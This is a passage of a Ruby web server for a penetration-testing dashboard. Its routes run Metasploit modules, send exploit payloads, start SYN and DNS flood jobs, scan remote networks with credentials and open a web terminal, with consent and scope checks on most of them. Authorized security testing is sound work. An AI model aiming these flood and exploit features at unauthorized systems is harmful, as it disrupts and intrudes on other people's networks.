      opts = (body['options'].is_a?(Hash) ? body['options'] : {}).transform_keys(&:to_sym).merge(
        consent: body['consent'], authorized: body['authorized'], task_id: task_id
      )
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = {
          status: 'running', tool: 'metasploit', module: module_name,
          target: target, started: Time.now.to_f
        }
      end
      Thread.new do
        begin
          results = NetworkAnalyzer::DashboardServer.run_auxiliary(module_name, target, opts)
          NetworkAnalyzer::DashboardServer.broadcast('aux_complete', results)
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end

      { status: 'running', task_id: task_id, module: module_name, target: target }.to_json
    end

    # Exploit
    post '/api/exploit/send' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = safe_target(body['target'])
      payload_type = body['payload_type'] || 'syn_flood'
      options = (body['options'] || {}).transform_keys(&:to_sym)

      return { error: 'invalid_target' }.to_json unless target

      denied = scope_denied?(target, 'exploit')
      return denied.to_json if denied

      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'exploit', target: target, started: Time.now.to_f }
      end
      NetworkAnalyzer::DashboardServer.send_exploit_payload(target, payload_type, options, task_id)
      { status: 'initiated', job_id: task_id, task_id: task_id, target: target }.to_json
    end

    get '/api/exploit/status/:target' do
      content_type :json
      target = params[:target]
      status = STATE_MUTEX.synchronize { STATE[:exploit_tests][target] }
      status ? status.to_json : { error: 'No active test' }.to_json
    end

    # Remote Scan
    post '/api/remote/scan' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      remote_ip = safe_target(body['remote_ip'])
      credentials = body['credentials']
      
      return { error: 'invalid_remote_ip' }.to_json unless remote_ip

      denied = scope_denied?(remote_ip, 'pivot')
      return denied.to_json if denied

      session_id = NetworkAnalyzer::DashboardServer.scan_remote_network(remote_ip, credentials)
      { session_id: session_id, status: 'scanning_started' }.to_json
    end

    get '/api/remote/status/:session' do
      content_type :json
      session = STATE_MUTEX.synchronize { STATE[:remote_sessions][params[:session]] }
      session ? session.to_json : { error: 'Session not found' }.to_json
    end

    # Flood/DDoS
    post '/api/flood/start' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      body = {} unless body.is_a?(Hash)
      raw_target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if raw_target.empty?
      target = safe_target(raw_target)
      return { error: 'invalid_target' }.to_json unless target
      flood_type = (body['type'] || 'tcp_syn').to_s

      unless explicit_consent?(body)
        denial = consent_denied.merge(target: target, type: flood_type, action: 'flood')
        begin
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'flood_start', target: target,
            result: { status: 'denied', reason: 'consent_required', type: flood_type, action: 'flood' }
          )
        rescue StandardError
          nil
        end
        return denial.to_json
      end

      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, 'flood')
      unless allowed
        denial = {
          status: 'denied', reason: 'target_out_of_scope', error: 'target_out_of_scope',
          target: target, type: flood_type, action: 'flood',
          detail: scope_info, simulated: false
        }
        begin
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'flood_start', target: target,
            result: { status: 'denied', reason: 'target_out_of_scope', type: flood_type,
                      action: 'flood', detail: scope_info.to_s[0, 160] }
          )
        rescue StandardError
          nil
        end
        return denial.to_json
      end

      begin
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'flood_start', target: target,
          result: { status: 'allowed', type: flood_type, action: 'flood',
                    consent: true, authorized: true }
        )
      rescue StandardError
        nil
      end

      duration   = body['duration']
      intensity  = body['intensity']
      port       = body['port'] || (flood_type == 'dns_flood' ? 53 : 80)
      dns_domain = flood_type == 'dns_flood' ? body['dns_domain'].to_s.strip : nil

      job_id = SecureRandom.hex(6)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][job_id] = { status: 'running', tool: 'flood', target: target, started: Time.now.to_f }
      end
      NetworkAnalyzer::DashboardServer.run_flood(target, flood_type, duration, intensity, port, job_id, dns_domain: dns_domain)

      { job_id: job_id, task_id: job_id, status: 'started', type: flood_type,
        duration: [[duration.to_i, 1].max, 300].min }.to_json
    end

    # Basic Tools
    get '/api/network/ips' do
      content_type :json
      ips = STATE_MUTEX.synchronize do
        (STATE[:discovered_ips] || []) +
        (STATE[:current_network] ? [STATE[:current_network][:ip]] : [])
      end.compact.map(&:to_s).reject(&:empty?).uniq
      {
        ips: ips,
        current_network: STATE[:current_network],
        gateway: STATE[:gateway],
        note: 'Yalnızca bu oturumda gerçekten keşfedilen adresler; sabit/sahte IP eklenmez.'
      }.to_json
    end

    post '/api/test/ping' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = safe_target(body['target'])
      return { error: 'invalid_target' }.to_json unless target

      count = [[body['count'].to_i, 1].max, 50].min

      begin
        output, _status = Open3.capture2e(*safe_ping_argv(target, count: count, timeout_sec: 2))
      rescue => e
        return { target: target, error: e.class.to_s }.to_json
      end

      case NetworkAnalyzer::Portable.platform
      when :windows
        loss   = output[/\((\d+)%\s+loss\)/i, 1]&.to_f || 100.0
        avg    = NetworkAnalyzer::Portable.parse_ping_ms(output)
        times  = output.scan(/[=<](\d+)ms/i).flatten.map(&:to_f)
      when :macos
        loss   = output[/(\d+\.?\d*)% packet loss/, 1]&.to_f || 100.0
        avg    = NetworkAnalyzer::Portable.parse_ping_ms(output)
        times  = output.scan(/time[=<]([\d.]+)/).flatten.map(&:to_f)
      else
        loss   = output[/(\d+)% packet loss/, 1]&.to_f || 100.0
        avg    = NetworkAnalyzer::Portable.parse_ping_ms(output)
        times  = output.scan(/time[=<]([\d.]+)/).flatten.map(&:to_f)
      end

      result = { target: target, loss_percent: loss, avg_ms: avg, times: times, output: output }
      STATE_MUTEX.synchronize do
        STATE[:ping_results] ||= {}
        STATE[:ping_results][target] = result.reject { |k, _| k == :output }.merge(tested_at: Time.now.iso8601)
      end
      result.to_json
    end

    post '/api/test/portscan' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = safe_target(body['target'])
      port_str = (body['ports'] || '22,80,443').to_s
      return { error: 'invalid_target' }.to_json unless target

      denied = scope_denied?(target, 'scan')
      return denied.to_json if denied

      ports = port_str.split(',').flat_map do |p|
        if p.include?('-')
          r = p.split('-').map(&:to_i)
          (r[0]..r[1]).to_a
        else
          [p.to_i]
        end
      end.first(200)

      scan_id = NetworkAnalyzer::DashboardServer.portscan_scan(target, ports)
      { scan_id: scan_id, status: 'started', target: target, total: ports.length }.to_json
    end

    get '/api/test/portscan/status/:scan_id' do
      content_type :json
      scan = STATE_MUTEX.synchronize { STATE[:portscan_results][params[:scan_id]] }
      scan ? scan.to_json : { error: 'Scan not found' }.to_json
    end

    post '/api/test/portscan/cancel/:scan_id' do
      content_type :json
      ok = NetworkAnalyzer::DashboardServer.cancel_portscan(params[:scan_id])
      { status: ok ? 'cancelled' : 'not_found', scan_id: params[:scan_id] }.to_json
    end

    post '/api/test/http' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      url = body['url'].to_s.strip
      return { error: 'No URL' }.to_json if url.empty?
      url = "http://#{url}" unless url.start_with?('http')

      begin
        uri = URI(url)
        return { error: 'link_local_blocked' }.to_json if uri.host.to_s.start_with?('169.254.') || uri.host.to_s == 'metadata.google.internal'
        start_time = Time.now
        http = Net::HTTP.new(uri.host, uri.port)
        http.use_ssl = uri.scheme == 'https'
        http.verify_mode = OpenSSL::SSL::VERIFY_NONE
        http.open_timeout = 5
        http.read_timeout = 10
        response = http.request(Net::HTTP::Get.new(uri.request_uri))
        ms = ((Time.now - start_time) * 1000).round(1)

        result = {
          url: url, status_code: response.code.to_i, response_time_ms: ms,
          server: response['server'], ssl: uri.scheme == 'https',
          location: response['location'],
          redirects_to_https: response['location'].to_s.start_with?('https://'),
          final_url: begin
            response['location'] ? URI.join(url, response['location']).to_s : url
          rescue
            url
          end
        }
        result.merge!(NetworkAnalyzer::DashboardServer.tls_probe(uri.host, uri.port)) if uri.scheme == 'https'
        STATE_MUTEX.synchronize do
          STATE[:http_tests] ||= {}
          STATE[:http_tests][url] = result.merge(tested_at: Time.now.iso8601)
        end
        result.to_json
      rescue => e
        { url: url, error: e.message, status_code: 0 }.to_json
      end
    end

    post '/api/test/traceroute' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = safe_target(body['target'])
      return { error: 'invalid_target' }.to_json unless target

      argv = if NetworkAnalyzer::Portable.platform == :windows
               ['tracert', '-h', '15', '-w', '2000', '-d', target]
             else
               ['traceroute', '-m', '15', '-q', '1', '-w', '2', '-n', target]
             end

      begin
        output, _status = Open3.capture2e(*argv)
      rescue => e
        return { target: target, hops: [], error: "#{e.class}: traceroute_unavailable" }.to_json
      end

      hops = NetworkAnalyzer::Portable.parse_traceroute(output)
      result = { target: target, hops: hops, raw: output }
      STATE_MUTEX.synchronize do
        STATE[:traceroute_results] ||= {}
        STATE[:traceroute_results][target] = result.reject { |k, _| k == :raw }.merge(tested_at: Time.now.iso8601)
      end
      result.to_json
    end

    # Eski Load Test (stress) paneli ve uçları kaldırıldı. Eski istemciler
    # sessizce "completed" veya 0/0/0 sonuç almasın diye kalıcı 410 Gone
    # döner; hiçbir worker/istek/kanıt üretilmez. Yerine /api/loadtest/*.
    LEGACY_STRESS_REMOVED = {
      status: 'removed', reason: 'legacy_stress_endpoint_removed',
      error: 'legacy_stress_endpoint_removed',
      detail: 'Eski Load Test / stress ucu kaldırıldı; kontrollü yük testi için /api/loadtest/start kullanın.',
      use: '/api/loadtest/start', simulated: false
    }.freeze

    post '/api/test/stress' do
      content_type :json
      status 410
      LEGACY_STRESS_REMOVED.to_json
    end

    get '/api/test/stress/status/:task_id' do
      content_type :json
      status 410
      LEGACY_STRESS_REMOVED.merge(task_id: params[:task_id].to_s).to_json
    end

    post '/api/test/stress/cancel/:task_id' do
      content_type :json
      status 410
      LEGACY_STRESS_REMOVED.merge(task_id: params[:task_id].to_s).to_json
    end

    post '/api/test/dns' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      domain = body['domain'].to_s.strip
      return { error: 'No domain' }.to_json if domain.empty?
      return { error: 'invalid_domain' }.to_json unless domain.match?(/\A[A-Za-z0-9.\-]+\z/) && domain.bytesize <= 253

      t0 = Time.now
      ips = begin
        Timeout.timeout(5) { Resolv.getaddresses(domain) }
      rescue
        []
      end
      ms = ((Time.now - t0) * 1000).round(1)
      ptr = ips.map do |ip|
        next nil if ip.start_with?('127.') || ip == '::1'
        begin
          Timeout.timeout(1.5) { Resolv.getname(ip) }
        rescue
          nil
        end
      end.compact

      records = {
        'A'    => ips.reject { |ip| ip.include?(':') },
        'AAAA' => ips.select { |ip| ip.include?(':') }
      }

      begin
        resolver = Resolv::DNS.new
        records['MX'] = resolver.getresources(domain, Resolv::DNS::Resource::IN::MX)
                                .map { |r| "#{r.preference} #{r.exchange}" }.first(10)
        records['NS'] = resolver.getresources(domain, Resolv::DNS::Resource::IN::NS)
                                .map { |r| r.name.to_s }.first(10)
        records['TXT'] = resolver.getresources(domain, Resolv::DNS::Resource::IN::TXT)
                                 .map { |r| r.strings.join }.first(10)
      rescue StandardError
        # Kayıt yoksa sessizce boş bırak; sahte kayıt üretilmez.
      ensure
        resolver&.close rescue nil
      end
      records.reject! { |_, v| v.nil? || v.empty? }

      result = { domain: domain, a_records: ips, records: records, ptr: ptr, ms: ms }
      STATE_MUTEX.synchronize do
        STATE[:dns_tests] ||= []
        STATE[:dns_tests] << result.merge(tested_at: Time.now.iso8601)
        STATE[:dns_tests] = STATE[:dns_tests].last(100)
      end
      result.to_json
    rescue => e
      { error: e.message }.to_json
    end

    post '/api/test/stability' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'] || '8.8.8.8'
      duration = [[body['duration'].to_i, 10].max, 120].min

      Thread.new do
        results = { up: 0, down: 0, changes: [], start: Time.now.to_f }
        last = true
        duration.times do
          ok = NetworkAnalyzer::DashboardServer.ping_host(target, 2)
          if ok != last
            results[:changes] << { time: Time.now.to_f, status: ok ? 'up' : 'down' }
            last = ok
            NetworkAnalyzer::DashboardServer.push_alert(
              severity: ok ? :info : :high,
              title: ok ? 'Connection Restored' : 'Connection Lost',
              detail: "#{target} is #{ok ? 'reachable' : 'unreachable'}"
            )
          end
          ok ? results[:up] += 1 : results[:down] += 1
          sleep 1
        end
        uptime_pct = (results[:up].to_f / duration * 100).round(1)
        NetworkAnalyzer::DashboardServer.broadcast('stability_done', {
          target: target, duration: duration,
          uptime_percent: uptime_pct,
          drops: results[:changes].count { |c| c[:status] == 'down' },
          changes: results[:changes]
        })
      end

      { status: 'started', target: target, duration: duration }.to_json
    end

    post '/api/scan/full' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      quick = body['quick'] || false

      Thread.new do
        begin
          NetworkAnalyzer::DashboardServer.broadcast('scan_started', { quick: quick, time: Time.now.to_s })
          results = {}

          # Interface & Network
          NetworkAnalyzer::DashboardServer.broadcast('scan_progress', { step: 'interface', pct: 5 })
          network = NetworkAnalyzer::DashboardServer.discover_current_network
          if network
            results[:interface] = { name: network[:interface], ip: network[:ip], subnet: network[:subnet] }
            STATE_MUTEX.synchronize do
              STATE[:current_network] = network
              STATE[:interface]       = network[:interface]
              STATE[:gateway]         = network[:gateway]
            end
          else
            results[:interface] = { name: 'unknown', ip: nil }
          end

          # Gateway
          NetworkAnalyzer::DashboardServer.broadcast('scan_progress', { step: 'gateway', pct: 25 })
          gw = network&.[](:gateway)
          if gw && !gw.empty?
            t0  = Time.now
            ok  = NetworkAnalyzer::DashboardServer.ping_host(gw, 2)
            lat = ((Time.now - t0) * 1000).round(1)
            results[:gateway] = { ip: gw, reachable: ok, latency_ms: lat }
          else
            results[:gateway] = { ip: nil, reachable: false }
          end

          # DNS
          NetworkAnalyzer::DashboardServer.broadcast('scan_progress', { step: 'dns', pct: 35 })
          dns_servers = ['8.8.8.8', '1.1.1.1']
          dns_times   = dns_servers.map do |s|
            t0  = Time.now
            Resolv.getname(s) rescue nil
            ((Time.now - t0) * 1000).round(1)
          end
          results[:dns] = { servers: dns_servers, avg_response_ms: dns_times.sum / dns_times.size.to_f }

          unless quick
            # Port scan (gateway veya genel hedef)
            NetworkAnalyzer::DashboardServer.broadcast('scan_progress', { step: 'ports', pct: 55 })
            scan_target = gw || network&.[](:ip) || '127.0.0.1'
            common_ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 8080]
            open_ports = []
            common_ports.each do |port|
              begin
                Timeout.timeout(1) { TCPSocket.new(scan_target, port).close }
                open_ports << { port: port, service: NetworkAnalyzer::DashboardServer.guess_service(port) }
              rescue; end
            end
            results[:ports] = { target: scan_target, open_ports: open_ports }

            # Device discovery
            NetworkAnalyzer::DashboardServer.broadcast('scan_progress', { step: 'devices', pct: 70 })
            if network
              devices = NetworkAnalyzer::DashboardServer.scan_network_devices(network)
              STATE_MUTEX.synchronize do
                STATE[:discovered_ips] = devices.map { |d| d[:ip] }
                devices.each { |d| STATE[:hosts][d[:ip]] = d }
              end
              results[:devices] = { count: devices.length, devices: devices }
            end
          end

          # Security score — sabit ağırlıklı aritmetik yerine gerçek scorer
          NetworkAnalyzer::DashboardServer.broadcast('scan_progress', { step: 'security', pct: 95 })
          open_ports = (results.dig(:ports, :open_ports) || []).map do |p|
            { port: p[:port], service: p[:service], banner: p[:banner].to_s }
          end
          scored = NetworkAnalyzer::SecurityScorer.calculate({
            interface: nil,
            network: { target: results.dig(:ports, :target), hosts: results.dig(:devices, :devices) || [] },
            ports: { open_ports: open_ports }, dns: {}, http_tests: {}
          })
          score = scored[:overall_score]
          risk  = 100 - score
          results[:security] = {
            security_score: score, risk_score: risk, grade: scored[:grade],
            method: 'security_scorer', findings: scored[:findings],
            recommendations: scored[:recommendations],
            risky_ports: open_ports.select { |p| [23, 21, 3389, 445].include?(p[:port]) }
          }

          STATE_MUTEX.synchronize do
            STATE[:last_scan]      = results
            STATE[:security_score] = score
            STATE[:risk_score]     = risk
            STATE[:security_grade] = scored[:grade]
            STATE[:threat_score]   = risk
            STATE[:score_context]  = {
              source: 'security_scan',
              at: Time.now.utc.iso8601,
              target: results.dig(:ports, :target),
              summary: nil
            }
          end

          NetworkAnalyzer::DashboardServer.broadcast('scan_completed', results)
        rescue => e
          NetworkAnalyzer::DashboardServer.broadcast('scan_error', { error: e.message })
        end
      end

      { status: 'started' }.to_json
    end

    post '/api/security/threat-check' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      ip = safe_target(body['ip'])
      return { status: 'error', error: 'invalid_target', simulated: false }.to_json unless ip

      if defined?(NetworkAnalyzer::AuthzScope)
        allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(ip, 'vuln')
        unless allowed
          return { status: 'error', error: 'target_out_of_scope', target: ip,
                   detail: scope_info.to_s, simulated: false }.to_json
        end
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'threat_check', target: ip, result: { sources: %w[local_ioc dnsbl abuseipdb virustotal] }
        )
      end

      result = NetworkAnalyzer::DashboardServer.check_threat(ip)
      if result.is_a?(Hash) && result[:verdict]
        task_id = SecureRandom.hex(8)
        result = result.merge(task_id: task_id)
        STATE_MUTEX.synchronize { STATE[:threat_results][task_id] = result }
      end

      NetworkAnalyzer::DashboardServer.push_alert(
        severity: result[:malicious] ? :critical : :info,
        title: result[:malicious] ? 'Malicious IP Detected' : 'IP Check Complete',
        detail: "#{ip} - #{result[:verdict]} (#{result[:confidence]}%)",
        recommendation: result[:malicious] ? 'Block in firewall immediately' : 'No action needed'
      )

      result.to_json
    end

    post '/api/analyze/firewall' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = safe_target(body['target'].to_s.strip.empty? ? STATE_MUTEX.synchronize { STATE[:gateway] } : body['target'])
      return { status: 'error', error: 'invalid_target', simulated: false }.to_json unless target

      if defined?(NetworkAnalyzer::AuthzScope)
        allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, 'vuln')
        unless allowed
          return { status: 'error', error: 'target_out_of_scope', target: target,
                   detail: scope_info.to_s, simulated: false }.to_json
        end
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'firewall_fingerprint', target: target, result: { method: 'ttl_and_tcp_probe' }
        )
      end

      begin
        output, _status = Open3.capture2e(*safe_ping_argv(target, count: 1, timeout_sec: 2))
      rescue => e
        return { target: target, error: e.class.to_s }.to_json
      end
      ttl    = output[/ttl[=:](\d+)/i, 1].to_i
      fw_type = case ttl
                when 64 then 'Linux/iptables'
                when 128 then 'Windows Firewall'
                when 255 then 'Cisco/Hardware'
                else 'Unknown/Custom'
                end

      test_ports = [22, 80, 443, 3389, 8080]
      filtered = {}
      mutex = Mutex.new
      probe_threads = test_ports.map do |port|
        Thread.new do
          state = begin
            Timeout.timeout(1) { TCPSocket.new(target, port).close }
            'open'
          rescue Timeout::Error
            'filtered'
          rescue Errno::ECONNREFUSED
            'closed'
          rescue
            'error'
          end
          mutex.synchronize { filtered[port] = state }
        end
      end
      probe_threads.each(&:join)
      filtered = filtered.sort.to_h

      { target: target, ttl: ttl, firewall_type: fw_type, ports: filtered,
        status: 'completed', simulated: false }.to_json
    end

    get '/api/threats' do
      content_type :json
      STATE_MUTEX.synchronize do
        {
          threat_ips: STATE[:threat_ips] || [],
          alerts: STATE[:alerts] || [],
          threat_score: STATE[:threat_score] || 0,
          results: (STATE[:threat_results] || {}).values.last(20)
        }.to_json
      end
    end

    get '/api/analyze/summary' do
      content_type :json
      STATE_MUTEX.synchronize do
        {
          hosts: STATE[:hosts] || {},
          interface: STATE[:interface],
          gateway: STATE[:gateway],
          threat_score: STATE[:threat_score] || 0
        }.to_json
      end
    end

    get '/api/connection/status' do
      content_type :json
      snap = STATE_MUTEX.synchronize do
        { interface: STATE[:interface], gateway: STATE[:gateway],
          network: STATE.dig(:current_network, :network),
          uptime_start: STATE[:uptime_start], packets_total: STATE[:packets_total] }
      end
      snap.merge(connected: !!(snap[:interface] && snap[:gateway])).to_json
    end

    post '/api/scan/start' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      net = NetworkAnalyzer::DashboardServer.discover_current_network || {}
      target = body['target'].to_s.strip
      target = net[:network].to_s if target.empty?
      return { error: 'Hedef belirlenemedi' }.to_json if target.empty?

      session_id = body['session'].to_s
      session_id = SecureRandom.hex(8) if session_id.empty?
      STATE_MUTEX.synchronize do
        STATE[:scan_sessions] ||= {}
        STATE[:scan_sessions][session_id] = { started: Time.now, status: :running, target: target }
      end

      Thread.new do
        begin
          NetworkAnalyzer::DashboardServer.broadcast('scan_progress', { session: session_id, step: 'network', pct: 10 })
          hosts = if target.include?('/')
                    NetworkAnalyzer::DashboardServer.discover_hosts_in(target).map { |h| h.is_a?(Hash) ? h[:ip] : h }.compact
                  else
                    [target]
                  end
          open = []
          ports = [22, 80, 443, 445, 3389, 8080]
          hosts.first(20).each_with_index do |host, idx|
            ports.each do |port|
              begin
                sock = Socket.tcp(host, port, connect_timeout: 0.5)
                sock.close
                open << { host: host, port: port }
              rescue
              end
            end
            NetworkAnalyzer::DashboardServer.broadcast('scan_progress', {
              session: session_id, step: 'ports', pct: 10 + (((idx + 1).to_f / [hosts.length, 20].min) * 80).round
            })
          end
          results = {
            target: target, network: net, hosts: hosts,
            open_ports: open, started_at: Time.now.iso8601, finished_at: Time.now.iso8601
          }
          STATE_MUTEX.synchronize do
            STATE[:scan_sessions][session_id] = { started: Time.now, status: :completed, results: results, target: target }
          end
          NetworkAnalyzer::DashboardServer.broadcast('scan_completed', { session: session_id, results: results })
        rescue => e
          STATE_MUTEX.synchronize do
            s = STATE[:scan_sessions][session_id] ||= {}
            s[:status] = :error
            s[:error] = NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
          end
          NetworkAnalyzer::DashboardServer.broadcast('scan_error', { session: session_id, error: e.message })
        end
      end

      { session: session_id, status: :started, target: target }.to_json
    end

    get '/api/scan/:session/status' do
      content_type :json
      sessions = STATE_MUTEX.synchronize { STATE[:scan_sessions] || {} }
      s = sessions[params[:session]]
      s ? { session: params[:session], status: s[:status], elapsed: (Time.now - s[:started]).round(2) }.to_json
        : { error: 'Session not found' }.to_json
    end

    post '/api/push' do
      content_type :json
      data = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::DashboardServer.broadcast(data['event'], data['data'])
      { received: true }.to_json
    end

    # ==========================================
    # WEBSOCKET
    # ==========================================
    get '/ws' do
      if Faye::WebSocket.websocket?(request.env)
        ws = Faye::WebSocket.new(request.env, nil, ping: 15)

        ws.on :open do
          CLIENTS_MUTEX.synchronize { CLIENTS << ws }
          ws.send(STATE_MUTEX.synchronize { STATE.to_json })
        end

        ws.on :close do
          CLIENTS_MUTEX.synchronize { CLIENTS.delete(ws) }
        end

        ws.rack_response
      else
        halt 400, 'WebSocket required'
      end
    end

    # ── Pentest WebSocket ─────────────────────────────────────
    get '/pentest' do
      if Faye::WebSocket.websocket?(request.env)
        ws = Faye::WebSocket.new(request.env, nil, ping: 15)

        ws.on :open do
          if defined?(NetworkAnalyzer::PentestEngine)
            NetworkAnalyzer::PentestEngine.register_websocket(ws)
            NetworkAnalyzer::PentestEngine.send_status(ws)
          end
        end

        ws.on :message do |event|
          if defined?(NetworkAnalyzer::PentestEngine)
            NetworkAnalyzer::PentestEngine.handle_message(ws, event.data)
          end
        end

        ws.on :close do
          if defined?(NetworkAnalyzer::PentestEngine)
            NetworkAnalyzer::PentestEngine.unregister_websocket(ws)
          end
        end

        ws.rack_response
      else
        halt 400, 'WebSocket required'
      end
    end

    # ── Web Terminal ───────────────────────────────────────────
    get '/terminal' do
      unless Faye::WebSocket.websocket?(request.env)
        content_type :text
        return 'WebSocket endpoint — use ws://'
      end

      ws = Faye::WebSocket.new(request.env, nil, ping: 15)

      ws.on :open do |event|
        if defined?(NetworkAnalyzer::PentestTerminal)
          NetworkAnalyzer::PentestTerminal.spawn(ws)
        else
          ws.send(JSON.generate({ event: 'error', message: 'PentestTerminal modülü yüklenmedi' }))
        end
      end

      ws.on :message do |event|
        next unless defined?(NetworkAnalyzer::PentestTerminal)
        data = JSON.parse(event.data) rescue { input: event.data }
        if data['input']
          NetworkAnalyzer::PentestTerminal.write_input(ws, data['input'])
        end
        if data['resize']
          NetworkAnalyzer::PentestTerminal.resize(ws, data['resize']['cols'], data['resize']['rows'])
        end
        if data['stop']
          NetworkAnalyzer::PentestTerminal.stop(ws)
        end
      end

      ws.on :close do |event|
        if defined?(NetworkAnalyzer::PentestTerminal)
          NetworkAnalyzer::PentestTerminal.cleanup(ws.object_id, ws)
        end
      end

      ws.rack_response
    end

    # Terminal komut geçmişi — Rapor bölümü için.
    # Yalnızca oturumda gerçekten girilen komutlar döner; çıktı kaydedilmez,
    # sahte kayıt üretilmez.
    get '/api/terminal/history' do
      content_type :json
      list = if defined?(NetworkAnalyzer::PentestTerminal)
               (NetworkAnalyzer::PentestTerminal.history(300) rescue [])
             else
               []
             end
      { status: 'ok', count: list.length, commands: list }.to_json
    end

    # ==========================================
    # EKSİK API ENDPOINT'LERİ
    # ==========================================

    # Bandwidth — aktif ölçüm oturumu yoksa gerçek sayaçları "cached" olarak verir.
    get '/api/bandwidth/current' do
      content_type :json
      usage = STATE_MUTEX.synchronize { (STATE[:device_usage] || {}).dup }
      total_out = usage.values.sum { |v| v[:out].to_i }
      total_in  = usage.values.sum { |v| v[:in].to_i }
      {
        source: 'cached_counters', timestamp: Time.now.iso8601,
        bytes_out: total_out, bytes_in: total_in,
        packets_total: STATE_MUTEX.synchronize { STATE[:packets_total] },
        note: 'Aktif hız ölçümü yok; değerler gerçek arayüz sayaçlarının son örneğidir.'
      }.to_json
    end

    get '/api/bandwidth/history' do
      content_type :json
      history = STATE_MUTEX.synchronize { STATE.dig(:bandwidth, :history) || [] }
      { history: history, count: history.length }.to_json
    end

    # DHCP — gerçek modül. Arayüz verilmezse aktif arayüz otomatik kullanılır.
    post '/api/dhcp/analyze' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      interface = NetworkAnalyzer::DashboardServer.safe_text(body['interface'].to_s.strip, 64)
      if interface.empty?
        interface = STATE_MUTEX.synchronize { STATE[:interface] } ||
                    NetworkAnalyzer::DashboardServer.discover_current_network&.dig(:interface)
      end
      return { status: 'error', message: 'Aktif arayüz belirlenemedi' }.to_json if interface.to_s.empty?
      begin
        result = NetworkAnalyzer::DHCP.analyze(interface)
        result[:interface] = NetworkAnalyzer::DashboardServer.safe_text(interface, 64)
        result.to_json
      rescue => e
        { status: 'error', message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
      end
    end

    # Honeypot — gerçek analyze_target(target); hedef yoksa açık hata.
    get '/api/honeypot/detect' do
      content_type :json
      target = params['target'].to_s.strip
      target = STATE_MUTEX.synchronize { STATE[:gateway].to_s } if target.empty?
      return { status: 'error', message: 'Hedef belirtilmedi (?target=)' }.to_json if target.empty?
      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, 'vuln')
      unless allowed
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'honeypot_denied', target: target, result: { detail: scope_info }
        )
        return { status: 'error', reason: 'target_out_of_scope', target: target, simulated: false }.to_json
      end
      begin
        result = NetworkAnalyzer::HoneypotDetector.new.analyze_target(target)
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'honeypot_detect', target: target,
          result: { status: result[:status], evidence_count: result[:evidence_count], probability: result[:probability] }
        )
        if result.is_a?(Hash) && %w[completed unavailable].include?(result[:status].to_s)
          id = SecureRandom.hex(8)
          STATE_MUTEX.synchronize do
            STATE[:honeypot_results][id] = result.merge(id: id, target: target, checked_at: Time.now.utc.iso8601)
          end
          result = result.merge(id: id)
        end
        result.to_json
      rescue => e
        { status: 'error', message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
      end
    end

    # ML — eğitilmiş model yok; gerçek paketler üzerinde robust istatistik.
    # İsteğe bağlı target: yalnızca gerçek yakalanmış paketler içinde filtre yapar.
    post '/api/ml/detect' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = NetworkAnalyzer::DashboardServer.safe_text(body['target'].to_s.strip, 64)

      unless target.empty?
        allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, 'scan')
        unless allowed
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'ml_filter_denied', target: target, result: { detail: scope_info }
          )
          return { status: 'error', reason: 'target_out_of_scope', target: target, simulated: false }.to_json
        end
      end

      packets = if body['packets'].is_a?(Array)
                  body['packets']
                else
                  STATE_MUTEX.synchronize { (STATE[:captured_packets] || []).last(200) }
                end
      unless target.empty?
        packets = packets.select do |p|
          p[:src_ip].to_s == target || p[:dst_ip].to_s == target
        end
      end

      begin
        result = NetworkAnalyzer::AnomalyDetector.new.analyze_packets(packets)
        unless target.empty?
          result[:target_filter] = target
          if result[:status] == 'unavailable' && result[:reason] == 'no_packets_captured'
            result[:reason] = 'no_packets_for_target'
            result[:note] = 'Bu hedef için gerçek yakalanmış paket yok; sabit skor üretilmez.'
          end
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'ml_detect', target: target,
            result: { status: result[:status], packets: result[:packets_analyzed] }
          )
        end
        result.to_json
      rescue => e
        {
          status: 'error', reason: e.class.to_s, simulated: false,
          error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
        }.to_json
      end
    end

    # MITRE ATT&CK — resmi STIX feed'i yoksa hiçbir TTP iddiası üretilmez.
    get '/api/mitre/status' do
      content_type :json
      NetworkAnalyzer::MitreEngine.status.to_json
    end

    post '/api/mitre/map' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
